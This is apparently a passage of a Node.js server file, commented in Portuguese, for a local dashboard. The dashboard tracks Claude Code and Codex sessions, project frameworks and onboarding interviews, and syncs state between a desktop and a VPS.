// Servidor local: serve a página, o JSON e um stream SSE.
// Sem dependência: http + fs nativos.

import http from 'node:http'
import fs from 'node:fs'
import * as SEG from './seguranca.mjs' // CC-722
import { corpoDoPedido, enviarJson } from './comprimido.mjs' // CC-1214
import os from 'node:os'
import path from 'node:path'
import { execFile, spawn, spawnSync } from 'node:child_process'
import { fileURLToPath } from 'node:url'
import { readJobs, summarize, writeMeta } from './jobs.mjs'
import * as observado from './observado.mjs'
/* `todosOsJobs` e não `readJobs`: a pasta de jobs de background está vazia
   nesta VPS, onde quase tudo é sessão interativa. Quem lê agente lê pelas DUAS
   fontes, senão o retrato sai vazio e o vazio parece resposta (CC-124/CC-232). */
import { PROJETOS_DIR as PROJETOS_DIR_SESSOES, readSessoes, todosOsJobs } from './sessoes.mjs'
import { readCodex as readCodexDaqui } from './codex.mjs' // CC-1131: as sessões do Codex entram no que a máquina manda à outra
import { perdidasDeTodas as perdidasDeTodasAsSessoes } from './fila.mjs'
// `casaClaude()` e não `os.homedir()`: é o único lugar que resolve a pasta
// `.claude`, e é o que faz `CC_HOME` isolar o painel de teste do real.
import { casaClaude, caminhoAutostart, memoriaDosProcessos, estadoServicoAsync, abrirJanelaTerminal, listarTerminais, wezterm } from './platform.mjs'
import { estadoGit } from './git.mjs'
import { mapear as mapearAvenidas, resumo as resumoAvenidas } from './avenidas.mjs'
import { mapear as mapearDependencias } from './dependencias.mjs'
import { mapear as mapearEstrutura, historicoDeCommits } from './estrutura.mjs'
import {
  alternarRota, corDaRota, humanizar as humanizarSilencio, lerQuadro, retratoDoQuadro,
} from './presenca.mjs'
import { buscar, lerGlossario, lerPalavrasDaTela, termosDe } from './glossario.mjs'
import {
  acrescentar as acrescentarMeu, marcar as marcarMeu, remover as removerMeu, tudo as tudoMeu,
  descartar as descartarMeu,
} from './meu.mjs'
import { origem as origemLocal } from './maquina-id.mjs'
import { mudancas as mudancasGit, salvar as salvarGit } from './salvarGit.mjs'
import { caminhoDe as caminhoDoProjeto, projetosComCaminho } from './caminho.mjs'
import { caminhoPorSprint, contaDaSemana } from './sprint.mjs'
let caminhoLista = null
let sprintsConta = null
import { adivinhar as adivinharProjeto, criar as criarPedido, detalhar as detalharPedido, listar as listarPedidos } from './pedidos.mjs'
import {
  LIMITE_PACOTE, LIMITE_ENVIO_COM_TEMPO_MS, enviar as enviarPacote, gravarPacote, lerPacotes, maquinasConhecidas,
  mesclar, mesclarTempo, montarPacote, validarPacote, pedirSessao, pegarPedidos, resumirBacklogs,
  pedirPermissao, ID_GANCHO, DECISOES_REMOTAS,
  pedirMensagem, maquinaDaConversa, ID_CONVERSA, TECLAS_REMOTAS, cicloCurto, conversaDeOutraMaquina, entregarMensagemRemota,
  receberPedidosParaVoce,
} from './federacao.mjs'
import { tarefas } from './tarefas.mjs'
/* O gate. Importado no TOPO, e não por `import()` dentro do handler: o handler
   de rota não é async, e `await` ali derruba o painel inteiro com erro de
   sintaxe, com o systemd reiniciando em laço. Custou uma tarde hoje, na rota
   vizinha. */
import {
  listar as listarGate, criar as criarGate, remover as removerGate, acrescentar as acrescentarGate, guardarAnexo as guardarAnexoGate,
  deOutraMaquina as deOutraMaquinaGate,
  gravarCabecalho as gravarCabecalhoGate, reconciliar as reconciliarGate,
  lerCabecalho as lerCabecalhoGate, ultimoDoAgente as ultimoDoAgenteGate, falasDe as falasDeGate,
} from './gate.mjs'
import { responder as responderGate, parar as pararGate, conversaAoVivo as conversaAoVivoGate, liberarPasta as liberarPastaGate, naFilaDe as naFilaDeGate } from './gateTurno.mjs'
import { vivo as vivoGate, todosOsModelos as todosOsModelosGate } from './gateAgentes.mjs'
import { INFO_MODELOS, INFO_ESFORCO, INFO_MODELOS_DATA } from './gateModelosInfo.mjs'
import { enderecoDe as enderecoDeGate } from './gateFotos.mjs'
import { arquivar, jobsHistoricos, marcosDe, mudouDesde } from './historico.mjs'
import { readUso, lerChamada as lerChamadaStatusline } from './uso.mjs'

/** O prefixo que marca uma conversa do coderoom dentro do campo `conversa`.
 *
 *  O painel de Sessões trata toda sessão do mesmo jeito, e o campo `conversa`
 *  é o que liga o cartão à sessão de verdade. A sessão do Claude Code é um
 *  terminal, e a resposta vai escrita nele (`decisao.mjs`). A do coderoom tem
 *  caminho próprio, e a mesma mensagem escrita no terminal errado seria
 *  mandada para lugar nenhum. O prefixo é o que separa os dois sem a tela
 *  precisar saber, e ele nasce em `cockpit2.mjs`, que é quem monta o cartão. */
const GATE_CONV = 'gate:'

/* CC-269: carregado uma vez, usado nas duas rotas de sincronia. Fica como
   promessa e não como `await` no topo, para o arranque do painel não esperar
   por ele. */
const sincronia = import('./sincronia.mjs')

/* CC-262: o resultado da última revisão das pendências dele, por id.
   Vive em memória e é preenchido por `revisarPendencias()` a cada minuto: as
   provas rodam comando de sistema, e a aba Trabalho não pode pagar isso. */
let REVISAO_PENDENCIAS = {}

/* CC-522: os projetos com algo a dizer no leitor do dia (fechou, espera ele,
   travou). Uma conta só para a rota da tela e para a gravação da manhã. */
function projetosDoLeitor() {
  return import('./backlog.mjs').then((B) => {
    const projetos = []
    for (const raiz of findProjects()) {
      const { itens, existe } = B.ler(path.join(raiz, 'docs', 'backlog.jsonl'))
      if (!existe) continue
      const l = B.leitorDoDia(itens)
      if (l.fechados || l.dele.length || l.travados.length) projetos.push({ raiz, nome: path.basename(raiz).replace(/^(VPS|PC)_/i, ''), ...l })
    }
    return projetos.sort((a, b) => b.fechados - a.fechados || b.dele.length - a.dele.length)
  })
}
import { estado as estadoMaquina } from './maquina.mjs'
/* CC-340: o retrato das travas desta máquina, para a tela poder pôr local e
   remota lado a lado. Com cache curto, porque este caminho responde de 2 em 2
   segundos e o retrato só muda quando alguém registra um hook. */
import { retratoComCache } from './travasDaMaquina.mjs'
import { lerRoadmap, ordenar as ordenarRoadmap } from './roadmap.mjs'
import { resumoDoProjeto } from './projetoResumo.mjs'
import { marcarRespondida as marcarRespondidaHist, listar as listarHistorico } from './decisaoHistorico.mjs'
import { trocarEstado as trocarEstadoRoadmap } from './roadmapEscrita.mjs'
import { ultimaMexida as ultimaMexidaRoadmap, chaveDe as chaveRoadmap } from './roadmapHistorico.mjs'
import { findProjects, projectsBase, projectsBases } from './install.mjs'
import { situacaoRotas } from './routia.mjs'
import { retratoRotas } from './rotas.mjs'
import { commitsDesde } from './gitlog.mjs'
import { digestTodos } from './digest.mjs'
import {
  ligar as ligarRemoto, desligar as desligarRemoto, estado as estadoRemoto, link as linkRemoto,
  conectar as conectarRemoto, desconectar as desconectarRemoto, reabrir as reabrirRemoto,
  caminhosDeVolta as voltasRemoto, dispensar as dispensarRemoto,
} from './remotecontrol.mjs'
import {
  baseRascunhos, prefixo as prefixoRascunho, listar as listarRascunhos, criar as criarRascunho,
  descartar as descartarRascunho, promover as promoverRascunho,
} from './rascunhos.mjs'
import { garantirMercado } from './mercado.mjs'
import {
  readServers, killServer, duplicados, recentes, projetosLancaveis,
  subirServidor, abrirLocal, esquecerCache,
} from './servers.mjs'
import {
  readPaineis, ligarPainel, desligarPainel, portaDe, falhaAoLigar,
  resolverBinario, _internals as paineisInternals,
} from './paineis.mjs'
import { readNotes, writeNotes, acrescentarNota } from './notes.mjs'
import * as docs from './documentos.mjs'
// estáticos, não `await import` dentro da rota: a função que trata a requisição
// não é async, e o `await` ali quebrou o servidor inteiro por erro de sintaxe —
// com o `npm test` passando, porque o gate não carregava este arquivo
import * as bancada from './bancada.mjs'
import * as bancadaCatalogo from './bancadaCatalogo.mjs'
import { montar as montarEscritorio } from './escritorio.mjs'
import { montar as montarTrabalho, carregar as carregarProjetos, projetosDe } from './trabalho.mjs'
import { todas as todasSiglas } from './siglas.mjs'
import { arquivosDeclarados } from './oficinas.mjs'
import {
  desligar as desligarFramework, gravar as gravarFramework, ler as lerFramework,
  ligar as ligarFramework, situacao as situacaoFramework, gravarSessao as gravarModoSessao,
  origemDoModo, fecharEntrevista,
} from './frameworkDisco.mjs'
import {
  METODOS,
  MODOS, PERFIS, acharModo as acharModoFramework,
  autorizar as autorizarFramework, avaliar as avaliarFramework, descreverAlvo,
  resolverPedido as resolverPedidoFramework,
  faltaNoPerfil, modoDe as modoDeFramework, perfilResolvido, perfisEmArvore,
  resumo as resumoFramework, trocarModo as trocarModoFramework,
  // CC-1085: os marcos da ideia viva
  avancar as avancarFramework, estadoInicial as estadoInicialFramework, palpiteDeMatriz, virar as virarIdeia,
} from './framework.mjs'
import {
  ROTEIRO as ROTEIRO_ENTREVISTA, aplicaveis as aplicaveisEntrevista, desfazer as desfazerEntrevista,
  progresso as progressoEntrevista, proxima as proximaEntrevista, responder as responderEntrevista,
  respostasDe as respostasEntrevista, textoDaPergunta, itensDoBacklog,
} from './entrevista.mjs'
import { criar as criarProjeto, gruposDe } from './novoProjeto.mjs'
import { ler as lerProduto } from './produto.mjs' // #produto (CC-902)
import { resumo as resumoTempo } from './tempo.mjs'
import {
  setTaxa, setCambio, setAssinatura, setGraficos, setMercado, setSessao, setServidor,
  setVpsConfig, setCalendario, removerCalendario, hookEnabled, setHookEnabled, readConfig,
  setMaquina, setFederacao, moduloLigado, setModuloProjeto, projetoDe, setPaineisMeus, setFoco, setEtiquetas,
  projetosDoQuadro, setProjetosDoQuadro, setPastasDeProjeto,
  CHAVE_TUDO, visitaGeral, setVisitaGeral, setTelaAberto, lerTelaAberto,
  revisorDe, setRevisor, acessoTesteDe, setAcessoTeste,
} from './config.mjs'
/* CC-243: os pedidos de autorização passam a chegar no painel, para ele decidir
   na tela.

   Importado no TOPO. A primeira versão usou `await import` dentro do handler de
   `/api/rotas`, que não é async, e derrubou o painel inteiro com
   `SyntaxError: Unexpected reserved word`. Importar aqui é seguro porque o
   comando de linha do módulo só roda quando ele é o arquivo chamado
   (`process.argv[1]`), nunca quando é importado. */
import {
  pendentes as pendentesDeRota, responder as responderPedidoDeRota,
} from '../hooks/routia/rota-pedidos.mjs'
import { agenda, esquecerCache as esquecerAgenda } from './calendario.mjs'
import { HOOKS, MODULOS as MODULOS_HOOKS } from './hooksCatalogo.mjs'
import { rodar as provarHooks, testeDe as provaTesteDe } from './hooksProva.mjs'
import { registradoTodos } from './hooksRegistro.mjs'
import { ouvidosVivos, ouvidoVivo, gravarCaixa } from './ouvido.mjs'
import { porProjeto } from './cockpit.mjs'
import { listarContainers } from './docker.mjs'
import { atualizarSnapshot, configurada as vpsConfigurada } from './vps.mjs'
import { SECOES as SECOES_VPS, veredito as veredictoVps } from './vpsSaude.mjs'
import { estado as estadoProcessos } from './processos.mjs'
import { estado as estadoRotinas, comparar as compararRotina, sincronizar as sincronizarRotina, remover as removerRotina } from './rotinas.mjs'
import { garantirCambio } from './cambio.mjs'
import * as shellChat from './shellChat.mjs'
import { responder as responderDecisao, fechar as fecharDecisao, reabrir as reabrirDecisao, enviarMensagem as mensagemDecisao, parar as pararSessao, permitir as permitirSessao, adiar as adiarDecisao, trazer as trazerDecisao, marcarPainelAberto, lerPedidosDoGancho, responderGancho, painelAbertoAgora, trocarConfig, telaDaConversa, tecla as teclaSessao } from './decisao.mjs'

const HERE = path.dirname(fileURLToPath(import.meta.url))
/* CC-397, 29/08: o painel em construção, servido AO LADO do que ele usa.
 *
 * Pedido dele: *"vamos executar um plano em etapas p nao atrapalhar o
 * funcionamento do meu fluxo atual (…) talvez um cockpit 2.0 e só trocar quando
 * estiver aprovado"*.
 *
 * O precedente é do próprio projeto, ao contrário: quando o painel novo assumiu
 * a raiz, o antigo continuou respondendo em `/v1`. Aqui a raiz continua sendo o
 * de todo dia, e o novo nasce num endereço próprio. A troca, quando ele
 * aprovar, é uma linha.
 *
 * ⚠️ **Isto é bifurcação com data para acabar, não um segundo painel.** O painel
 * é um arquivo só, e duas versões vivas são duas telas para consertar quando
 * algo quebrar. */
/* ⚠️ **`ui_novo.html`, e NÃO `ui_v3.html`.** O nome da série estava queimado:
 * um `src/ui_v3.html` já existiu e foi para o `.gitignore` em 20/08, corrompido
 * com dois documentos HTML dentro do mesmo arquivo. A regra continua lá, com o
 * motivo escrito, e reusar o nome fazia o arquivo novo ser ignorado em silêncio:
 * o commit saiu SEM ele, e o git avisou por sorte.
 * Nome com história ruim se confere no `.gitignore` antes de reusar. */
const UI_V3 = path.join(HERE, 'ui_novo.html')
/* CC-461, 10/09: a versão simples, servida AO LADO do atual, sem mexer nele.
   Renomeada para `ui_cockpit2.html` em 11/09 por decisão dele numa sessão
   paralela: a tela deixou de ser "a versão simples" e virou o Cockpit 2. */
const UI_COCKPIT2 = path.join(HERE, 'ui_cockpit2.html')
const GRAFICOS = path.join(HERE, 'graficos.js')
/* O alvo quando ninguém escolheu projeto no filtro.
   `process.cwd()` NÃO serve: como serviço do systemd o painel roda de outro
   diretório, e a bancada respondia "o framework está desligado aqui" sobre uma
   pasta que não era projeto nenhum. A raiz do próprio código é estável em
   qualquer forma de subir o painel. */
const RAIZ_DO_PAINEL = path.join(HERE, '..')

/**
 * `cwd` explícito vence. Sem ele, resolve pelo nome do projeto: (1) o `cwd`
 * que algum job daquele projeto já gravou no histórico (CC-23) — preferível,
 * é o caminho que de fato gerou aquele `project`; (2) `findProjects()`,
 * casando pelo nome da pasta, pro projeto que nunca rodou um agente.
 */
function cwdDoProjeto(cwd, projeto) {
  if (cwd) return cwdPermitido(cwd) ? cwd : '' // CC-722: pasta fora dos projetos não vale
  if (!projeto) return ''
  // vivos:[] de propósito — aqui quero TODO job já visto, vivo ou não
  const doHistorico = jobsHistoricos([]).mortos.find((j) => j.project === projeto && j.cwd)?.cwd
  return doHistorico || findProjects().find((p) => path.basename(p) === projeto) || ''
}

/** Estado do framework num projeto, do jeito que a tela precisa: existe, está
 *  ligado, em que fase, e a frase do que falta. A frase vem do motor, para a
 *  tela e o hook nunca discordarem sobre o mesmo projeto. */
function retratoFramework(raiz) {
  const s = situacaoFramework(raiz)
  if (!s.existe) return s
  const a = avaliarFramework(s.estado.metodo, s.estado)
  const modo = modoDeFramework(s.estado)
  return {
    existe: true,
    ligado: s.ligado,
    modo: modo.id,
    tituloModo: modo.titulo,
    explicaModo: modo.explica,
    modoTrava: Boolean(modo.trava),
    /* CC-362: o modo nunca viaja sozinho, a origem vai junto. São três camadas
       capazes de decidi-lo (projeto, marca 🎚 na linha da rota, capa da sessão),
       e a tela mostrava só o nome. Quando a rota vencia, o cartão anunciava o
       modo do projeto e a trava usava outro, sem nada dizer que havia terceira
       opinião. `de` é para o código escolher o rótulo, `texto` é a frase pronta
       para quem lê: a tela e o aviso de abertura da sessão usam a MESMA, senão
       as duas voltam a divergir por caminhos separados. */
    origemModo: origemDoModo(s.estado).de,
    origemModoTexto: origemDoModo(s.estado).texto,
    rotaDoModo: s.estado._rota || null,
    autorizado: s.estado.autorizado || [],
    /* CC-91 parte 3: o que eu pedi e ele ainda não liberou.
       CC-413: cada pedido chega TRADUZIDO, com o que trava e o que muda ao
       liberar. A conta é aqui e não na tela porque os dois painéis leem esta
       mesma rota, e duas traduções acabariam discordando. O `existe` sai do
       disco: criar arquivo novo e alterar um que já roda são riscos diferentes,
       e a frase precisa dizer qual dos dois é. */
    pedidos: (s.estado.pedidos || []).map((pd) => {
      let existe = null
      try { existe = fs.existsSync(path.join(raiz, pd.alvo)) } catch { existe = null }
      return { ...pd, ...descreverAlvo(pd.alvo, { existe }) }
    }),
    modos: Object.values(MODOS).map((m) => ({ id: m.id, titulo: m.titulo, explica: m.explica })),
    /* Os perfis (17/08): a tela mostra a PROFISSÃO, porque é o que ele reconhece
       de relance. Cada um leva o que exige e o que desliga, para a escolha não
       ser um nome bonito sem consequência declarada. */
    perfil: s.estado.perfil || null,
    /* CC-394: o método e o catálogo deles. Até 29/08 o método viajava só como
       nome, e não havia lista: a tela não tinha como oferecer escolha porque
       não sabia o que existia. */
    metodo: s.estado.metodo || 'mvp-basico',
    metodos: Object.values(METODOS).map((m) => ({
      id: m.id,
      titulo: m.titulo,
      fases: m.fases.map((f) => f.titulo),
    })),
    /* Em ÁRVORE: ele corrigiu em 17/08 que Perito, Pesquisador e Revisor são
       variações do Depurador, não papéis soltos. `falta` diz o que este papel
       está exigindo agora, para a escolha não parecer decorativa. */
    perfis: perfisEmArvore().map((p) => {
      const monta = (x) => {
        const r = perfilResolvido(x.id)
        return {
          id: x.id, titulo: x.titulo, contrataria: x.contrataria, entrega: x.entrega || null,
          exige: r.exige, desliga: r.desliga, teto: r.teto,
        }
      }
      return { ...monta(p), subs: p.subs.map(monta) }
    }),
    faltaPerfil: faltaNoPerfil(s.estado),
    fase: a.fase,
    tituloFase: a.tituloFase,
    portaoAberto: a.portaoAberto,
    pendencias: a.pendencias,
    /* CC-386, 28/08: o PASSO em que o projeto está, e qual é o próximo.
     *
     * Pedido dele ao desenhar o projeto que nasce de texto solto: *"eu coloco o
     * projeto e ele começa a fazer perguntas e vamos desenvolvendo"*. Para isso
     * a tela precisa saber o que vem agora, e ela não sabia: recebia a fase e as
     * pendências, e cabia a quem olha deduzir o próximo gesto.
     *
     * A causa medida do problema é outra, e mais simples: dos 11 projetos com
     * framework, ZERO responderam a entrevista. Ela mora atrás de um botão
     * dentro de um bloco que nasce fechado. Ninguém a encontra, então ninguém a
     * faz, então o MVP continua sendo digitado à mão e o roadmap nasce vazio.
     *
     * `passo` é a frase do que fazer agora, e `acao` diz à tela qual botão
     * destacar. Sem os dois, "o que falta" continua sendo uma lista de
     * pendências que não aponta para lugar nenhum. */
    ...(() => {
      const prog = progressoEntrevista(s.estado)
      const fezEntrevista = Boolean(s.estado?.entrevista?.terminou)
      const temMvp = Boolean(String(s.estado?.mvp?.nome || '').trim())
      const entrevista = { feitas: prog.feitas, total: prog.total, terminou: s.estado?.entrevista?.terminou || null }

      /* #produto (CC-902): no método Criação de produto, até o planejamento, quem conduz é o arquiteto em cartões */
      if (s.estado?.metodo === 'produto' && !['planejamento', 'execucao'].includes(a.fase)) {
        return { entrevista, passo: 'responda as perguntas da criação de produto', acao: 'produto' }
      }
      /* A ordem das perguntas é a ordem do trabalho: primeiro descobrir o que é
         o projeto, depois planejar, depois construir. */
      if (!fezEntrevista && !temMvp) {
        return {
          entrevista,
          passo: prog.feitas
            ? `a entrevista está no meio: ${prog.feitas} de ${prog.total} respondidas`
            : 'comece pela entrevista: ela define o que é pronto e escreve o backlog',
          acao: 'entrevista',
        }
      }
      if (a.fase === 'planejamento') {
        return { entrevista, passo: a.pendencias?.[0] || 'escreva o backlog e escolha por onde começar', acao: 'planejar' }
      }
      if (!a.portaoAberto) return { entrevista, passo: a.pendencias?.[0] || 'falta fechar o portão desta fase', acao: null }
      return { entrevista, passo: a.ultima ? 'tudo pronto nesta fase' : 'o portão está aberto: dá para avançar de fase', acao: 'avancar' }
    })(),
    resumo: resumoFramework(s.estado.metodo, s.estado),
    mvp: s.estado.mvp || null,
    mudancasDeEscopo: (s.estado.historico || []).filter((h) => h.tipo === 'escopo').length,
    /* CC-1085: os marcos de maturidade da ideia. Só o método `ideia-viva` leva
       isto; nos outros é `null` e o cartão não desenha nada. A conta (qual marco
       é o atual, qual o palpite de matriz) é do motor, não da tela, para os dois
       painéis e o `cc framework marco` nunca discordarem. */
    ideiaViva: s.estado.metodo === 'ideia-viva' ? {
      marcos: METODOS['ideia-viva'].fases.map((f, i) => ({
        id: f.id, titulo: f.titulo, estado: i < a.indice ? 'feito' : i === a.indice ? 'atual' : 'adiante',
      })),
      atual: a.fase,
      explica: a.explica,
      ultima: a.ultima,
      frase: s.estado.ideia?.frase || '',
      rascunho: s.estado.ideia?.rascunho || null,
      matriz: s.estado.ideia?.matriz || [],
      matrizConfirmada: s.estado.ideia?.matrizConfirmada || null,
      usoReal: s.estado.ideia?.usoReal || null,
      palpite: palpiteDeMatriz(s.estado),
      viradas: (s.estado.historico || []).filter((h) => h.tipo === 'virada').length,
    } : null,
  }
}

/**
 * CC-133, segunda fatia: a entrevista do jeito que a TELA precisa.
 *
 * A primeira fatia entregou o roteiro que se reescreve pela resposta, e só pela
 * linha de comando. Ele não trabalha na linha de comando: trabalha no celular,
 * olhando o painel. Uma entrevista que só existe no terminal é, na prática, uma
 * entrevista que não existe.
 *
 * O que vai para a tela é o mesmo que o terminal vê — pergunta da vez, opções,
 * progresso — mais uma coisa que só a tela precisa: **o que já foi respondido**,
 * com o texto de cada resposta. No terminal a conversa fica na rolagem; na
 * página, sem essa lista, cada pergunta chega sem passado e ele não tem como
 * conferir o que disse antes de decidir voltar atrás.
 *
 * O progresso é sobre o roteiro APLICÁVEL, nunca sobre as 12 perguntas: a lista
 * cresce e encolhe conforme ele responde, e "3 de 12" quando o roteiro dele tem
 * 6 seria uma barra que anda para trás sozinha.
 */
export function retratoEntrevista(raiz) {
  const estado = lerFramework(raiz)
  if (!estado) return { existe: false, ligado: false }
  const respostas = respostasEntrevista(estado)
  const respondidas = aplicaveisEntrevista(respostas)
    .filter((p) => respostas[p.id] !== undefined)
    .map((p) => ({
      id: p.id,
      header: p.header,
      /* O texto da pergunta é recalculado, não guardado: ele depende das
         respostas atuais, e uma resposta trocada depois reescreve a frase. Ler
         a versão congelada faria a lista contar uma conversa que não aconteceu. */
      pergunta: textoDaPergunta(p, respostas),
      texto: respostas[p.id].texto,
      valor: respostas[p.id].valor || null,
      // CC-1086: de onde veio (ele, prosa, pesquisa) e as fontes da pesquisa, para a tela pedir a confirmação
      de: respostas[p.id].de || 'ele',
      fontes: respostas[p.id].fontes || null,
    }))
  return {
    existe: true,
    ligado: estado.ligado !== false,
    proxima: proximaEntrevista(estado),
    ...progressoEntrevista(estado),
    respondidas,
    terminou: estado.entrevista?.terminou || null,
    roteiro: ROTEIRO_ENTREVISTA.length,
  }
}

const snapshot = () => {
  const doBackground = readJobs()
  // O CLI apaga job antigo, e com ele a única cópia dos to-dos. Arquivar aqui
  // é barato: só grava quando algo mudou, e o painel já releu tudo mesmo.
  // Só os jobs de verdade são arquivados: sessão interativa é derivada do
  // transcrito, que o Claude Code guarda sozinho.
  arquivar(doBackground)

  // CC-51: as sessões interativas entram junto. Sem isso o painel fica cego
  // para quem trabalha pelo Remote Control (o caso da VPS, onde não existe
  // NENHUM job de background e a aba aparecia vazia com trabalho acontecendo).
  // `ignorar` evita a mesma sessão aparecer duas vezes quando ela tem job.
  const interativas = readSessoes(Date.now(), {
    ignorar: doBackground.flatMap((j) => [j.id, j.sessionId]),
  })
  /* CC-1131, medido em 23/11 nos dois painéis reais: o que uma máquina manda à outra sai DAQUI, e as sessões do Codex
     entravam só em `todosOsJobs` (a tela). Resultado: o PC e a VPS nunca viam as sessões do Codex um do outro. */
  let doCodex = []
  try { doCodex = readCodexDaqui(Date.now()) } catch { doCodex = [] }
  const jobs = [...doBackground, ...interativas, ...doCodex]

  /* CC-466: o que a sessão FEZ, lido do transcrito, sem ela precisar contar.
   *
   * Medido em 11/09, nas duas fontes: 13 das 18 sessões desta máquina não
   * reportavam nada, e todas as mudas eram interativas. `cc set` descobre o
   * job pelo ambiente, que sessão interativa não tem, então o protocolo
   * dependia do agente lembrar de um comando que ali nem funciona.
   *
   * Isto NÃO substitui o reporte: quando o agente declarou assunto e frente,
   * o que ele declarou continua valendo, porque ele sabe o PORQUÊ e o
   * transcrito só sabe o quê. Isto preenche o silêncio, que era a maioria.
   *
   * Barato: lê a cauda de 256 KB com cache por tamanho e mtime, igual ao
   * `transcript.mjs`. Transcrito que não cresceu não é relido. */
  for (const j of jobs) {
    try {
      const arquivo = j.transcript || observado.transcritoDe(j.sessionId || j.id)
      const r = observado.observar(arquivo, { raiz: j.cwd })
      if (!r.leu) continue
      j.feito = {
        arquivos: r.arquivos.slice(0, 6),
        escritas: r.escritas,
        testes: r.testes,
        commits: r.commits,
        frase: observado.frase(r),
      }
    } catch { /* transcrito ilegível não pode derrubar o retrato inteiro */ }
  }

  // Vai junto do snapshot porque tem que aparecer em toda aba, sempre: é
  // leitura de um JSON de 200 bytes, não pesa no tique de 2s.
  //
  // `cockpit` também vem pronto do servidor, pelo mesmo motivo do `summary`:
  // é derivado dos mesmos jobs (map/sort em memória, zero I/O) e a lógica de
  // ordenação por urgência mora em `cockpit.mjs`, que o `npm test` cobre —
  // duplicá-la em JS de navegador seria ter duas verdades pra "o que é
  // urgente".
  //
  // CC-33: `visitas` e `marcosDe` vão junto — o config e o histórico já são
  // lidos em outras rotas com o mesmo custo (JSON pequeno), então entra no
  // tique de 2s sem pesar.
  const cfg = readConfig()
  const visitas = cfg.visitas

  // CC-47: as outras máquinas entram aqui. Ler os pacotes é abrir alguns JSON
  // pequenos de disco local, não é rede: quem fala rede é o empurrador, e só
  // quando está configurado.
  const eu = origemLocal(cfg)
  const pacotes = lerPacotes()
  const todos = mesclar(jobs, pacotes, eu)

  const cockpit = porProjeto(todos, { visitas, marcosDe: (p, o) => marcosDe(p, { ...o, jobs: todos }) })
  return {
    jobs: todos,
    summary: summarize(todos),
    cockpit,
    uso: usoDaConta(readUso(), pacotes),
    maquinas: maquinasConhecidas(pacotes, eu, retratoComCache(jobs)),
    maquina: eu,
    /* CC-121: o que ESTA máquina tem, para a navegação não oferecer tela que
       abre vazia. No telefone, cinco das dezessete levavam a lugar nenhum.

       **Tudo aqui custa microssegundos, e essa é a regra do campo.** Estas telas
       são caras justamente quando ABREM (varrer portas leva segundos, ler
       roadmap de vinte projetos idem), então a navegação não pode perguntar a
       elas: perguntaria a cada 2 segundos. O que entra aqui é config já lida e
       existência de arquivo, nunca varredura.

       `vps` sai de `vpsConfigurada()` e não do host escrito no config: nesta VPS
       o painel roda em modo local, sem host nenhum, e a aba funciona. Olhar só o
       host esconderia a tela exatamente onde ela tem dado.

       `escritorio` pergunta se o programa existe nesta máquina, não se ele está
       no ar: painel parado continua sendo painel que dá para ligar, e a tela
       serve para isso. */
    tem: {
      vps: vpsConfigurada(),
      escritorio: paineisInternals.definicoes()
        .some((p) => Boolean(resolverBinario(p.cmd, { fork: p.fork }))),
    },
    at: Date.now(),
  }
}

/**
 * O uso do plano é da CONTA, não da máquina: as janelas de 5 horas e de semana
 * são as mesmas em qualquer lugar onde o Felipe esteja logado. Então vale a
 * leitura mais recente, venha de onde vier.
 *
 * Isso conserta um buraco medido em 14/08: a statusLine **não roda em sessão
 * Remote Control**, e por isso a VPS nunca gravou `control-center-uso.json`.
 * Instrumentei a statusline com um `tee` e, depois de várias respostas, o
 * arquivo continuava sem existir. Trabalhando pelo celular, o uso do plano
 * simplesmente não é coletado aqui; o número que vem do desktop é tão válido
 * quanto, e a marca `origem` diz de onde veio.
 */
function usoDaConta(local, pacotes) {
  const candidatos = [
    local ? { ...local, origem: null } : null,
    ...pacotes.map((p) => (p.uso ? { ...p.uso, origem: p.maquina } : null)),
  ].filter(Boolean)
  /* CC-261: por que ESTA máquina não tem número próprio.
     Sem isso a tela só sabe dizer que o dado é de outra máquina, e não POR QUE
     o daqui não existe. São dois motivos com consertos diferentes: a barra de
     status nunca ter sido chamada (o caso do Remote Control, sem terminal), ou
     ter sido chamada e não trazer `rate_limits`. */
  const chamada = lerChamadaStatusline()
  const diagnostico = local ? null : (!chamada
    ? 'a barra de status nunca rodou nesta máquina'
    : (chamada.comDado
      ? 'a barra rodou e trouxe o número, mas ele não foi gravado'
      : `a barra rodou ${chamada.vezes}x aqui e nunca trouxe o número do plano`))
  if (!candidatos.length) return diagnostico ? { semDadoPorque: diagnostico } : null
  return { ...candidatos.sort((a, b) => (b.em || 0) - (a.em || 0))[0], semDadoLocalPorque: diagnostico }
}

/**
 * O lado cliente da federação: manda o estado desta máquina para o servidor.
 *
 * Só os dados baratos vão a cada ciclo (agentes e uso, que já estão em memória
 * pelo snapshot). Tempo e histórico ficam de fora deste caminho de propósito:
 * varrer transcrito custa segundos e não pode entrar num timer curto, a mesma
 * regra que vale para as portas, a VPS e os processos.
 */
/**
 * Quando o tempo entrou no pacote pela última vez.
 *
 * Ele vai junto a cada 10 minutos, e não a cada 30 segundos como o resto:
 * `resumoTempo()` varre os transcritos, o que custa segundos e centenas de MB
 * no PC do Felipe. A mesma regra das portas, da VPS e dos processos, só que
 * aqui com um relógio em vez de um clique.
 */
let ultimoTempoEnviado = 0
let pastasEnviadas = false // CC-861: as pastas de projeto já chegaram ao cofre neste processo
const INTERVALO_TEMPO_MS = 10 * 60 * 1000
/* 22/12: envio com a varredura que estoura o tempo não pode refazer a varredura a cada 30 s. Só falha por TEMPO
   adia (5 min); rede caída continua tentando de novo, como decidido no CC-208. */
let tempoAdiadoAte = 0
const ADIA_TEMPO_APOS_ESTOURO_MS = 5 * 60 * 1000

/* CC-353: os servidores locais também viajam.
 *
 * Pergunta dele em 25/08: *"eu quero poder ver os servidores locais do desktop
 * etc, tudo que puder, ok? você incluiu isso também?"*. Não tinha incluído, e o
 * medido é pior: o campo `servidores` existe no pacote **desde o começo da
 * federação e nunca foi preenchido**. Quem montava o pacote simplesmente não
 * passava a lista, então ela viajava vazia, e um campo vazio que persiste dá a
 * impressão de que a máquina não tem servidor nenhum.
 *
 * Vai no mesmo ritmo do tempo, e pelo mesmo motivo: varrer as portas custa
 * ~3s e não pode entrar no empurrão de 30 em 30 segundos. Dois minutos é folga
 * suficiente para ele ver um servidor que acabou de subir sem a varredura
 * dominar a máquina. */
let ultimoServidoresEnviado = 0
const INTERVALO_SERVIDORES_MS = 2 * 60 * 1000

/* CC-165: o retrato do último empurrão, para a tela poder responder "está
 * mesmo sendo enviado?".
 *
 * Pergunta dele, e ela não tinha resposta na tela: *"como garantimos que tá
 * tudo sendo vigiado e enviado pro cockpit na VPS?"*. O timer engole o erro
 * de propósito (`.catch(() => {})`), senão uma queda de rede derrubaria o
 * painel — mas engolir sem registrar é o mesmo defeito do `total: 0` do
 * CC-124: silêncio com cara de sucesso. Agora o erro fica guardado aqui e
 * aparece na tela.
 *
